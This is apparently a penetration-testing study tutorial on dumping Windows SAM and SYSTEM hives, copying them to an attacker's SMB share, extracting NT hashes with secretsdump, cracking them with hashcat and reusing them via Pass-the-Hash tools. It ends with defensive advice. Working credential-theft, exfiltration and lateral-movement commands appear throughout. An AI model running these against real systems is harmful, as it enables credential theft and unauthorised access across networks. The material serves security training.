# From SAM to the Network: Dumping Hashes and Pass-the-Hash

> How Windows stores local password hashes, how to extract and crack them — and why you often don't need to crack them at all. A hands-on walkthrough of the SAM → secretsdump → Pass-the-Hash chain.

**By Red** · PNPT prep · generic methodology only, no real exam content (NDA).

---

## What the SAM actually is

The **SAM** (Security Account Manager) is the database that holds the **local** account password hashes on a Windows machine — the local Administrator, local users, service accounts. Two things protect it:

1. It is **locked** while Windows is running — you can't just copy `C:\Windows\System32\config\SAM` out from under a live OS.
2. It is **encrypted** with a key (the *boot key* / syskey) that lives in the **SYSTEM** hive.

That second point is the one people miss:

> **You need BOTH files.** The SAM holds the encrypted hashes; the SYSTEM hive holds the key that decrypts them. One without the other is useless.

## Getting the two hives off the target

Once you have administrative access (SYSTEM or local admin), you can save both hives. Two common routes:

**Option A — save the hives with `reg`:**
```cmd
reg save HKLM\SAM    C:\temp\sam.save
reg save HKLM\SYSTEM C:\temp\system.save
```

**Option B — exfiltrate them to Kali** (e.g. over an authenticated SMB share you host), then work on them offline. On a modern target, anonymous SMB is refused, so stand up an authenticated share:

```bash
# On Kali:
smbserver.py share . -smb2support -user red -password red
```
```cmd
:: On the target:
net use \\10.x.x.x\share /user:red red
copy C:\temp\sam.save    \\10.x.x.x\share\
copy C:\temp\system.save \\10.x.x.x\share\
```

> **Lesson — direction and auth.** The file server runs on Kali; the target does the copying *out*. Modern Windows won't touch an anonymous share, so the SMB server must require a username/password.

## Extracting the hashes: secretsdump

With both files on Kali, impacket's `secretsdump` does the decryption for you:

```bash
secretsdump.py -sam sam.save -system system.save LOCAL
```

Output looks like:

```
Administrator:500:aad3b435...:<NT hash>:::
admin:1001:aad3b435...:<NT hash>:::
```

Reading an NThash line — `user:RID:LM:NT:::`:
- **RID 500** is always the built-in local Administrator; **RID 1001+** are the accounts you created.
- Modern systems don't use **LM** hashes (the `aad3b435...` is the empty-LM placeholder) — the part you care about is the **NT hash**, the **4th field**.

## Two ways forward

### 1. Crack it (if you want the plaintext)

Feed just the NT hashes to hashcat in NTLM mode:

```bash
hashcat -m 1000 -a 0 nt_hashes.txt rockyou.txt
```

Plaintext is valuable because it's **portable** — people reuse passwords across Windows, SSH, web portals, VPNs. A cracked password is a master key you try *everywhere*.

### 2. Don't crack it — Pass-the-Hash

For Windows/NTLM authentication, you often **don't need the plaintext at all**. The NT hash *is* the credential. Pass it directly:

```bash
# authenticate + run as that user, hash only:
crackmapexec smb 10.x.x.x -u Administrator -H <NT_hash>
impacket-psexec -hashes :<NT_hash> Administrator@10.x.x.x
evil-winrm -i 10.x.x.x -u Administrator -H <NT_hash>
```

> **Lesson — hash vs plaintext.** A Pass-the-Hash works only against **Windows / NTLM** authentication, but needs no cracking. Plaintext is slower to get but works **everywhere** (password reuse). Grab the hash for immediate lateral movement; crack it when you want reuse across other services.

## Matching the credential to the account

A small but real skill: after cracking, **match each hash/password back to the account it belongs to** by its RID and username. Cracking the RID 500 hash gives you the local Administrator password specifically — knowing *which* account you hold tells you *where* it will work.

## Why this is lateral movement

A local admin hash on one machine frequently unlocks **other** machines — especially where the same local admin password was imaged across a fleet (a classic finding). One SAM dump → one Pass-the-Hash → a foothold on every machine sharing that credential.

## How to defend against it

- **LAPS** (Local Administrator Password Solution) — unique, rotating local admin passwords per machine, so one dumped hash doesn't unlock the fleet.
- Restrict and monitor administrative logons; alert on `secretsdump`/`psexec`-style behaviour (service creation, remote SAM access).
- Enforce long, unique passwords so cracking stays expensive.
- Limit where privileged accounts can log on (tiering), so a stolen hash has nowhere to go.

---

*Built by **Red** as part of my PNPT prep · built with AI assistance for formatting · Licensed CC BY-NC 4.0 — free to use and share with credit, not for sale · No real exam content (NDA) · Generic methodology only.*
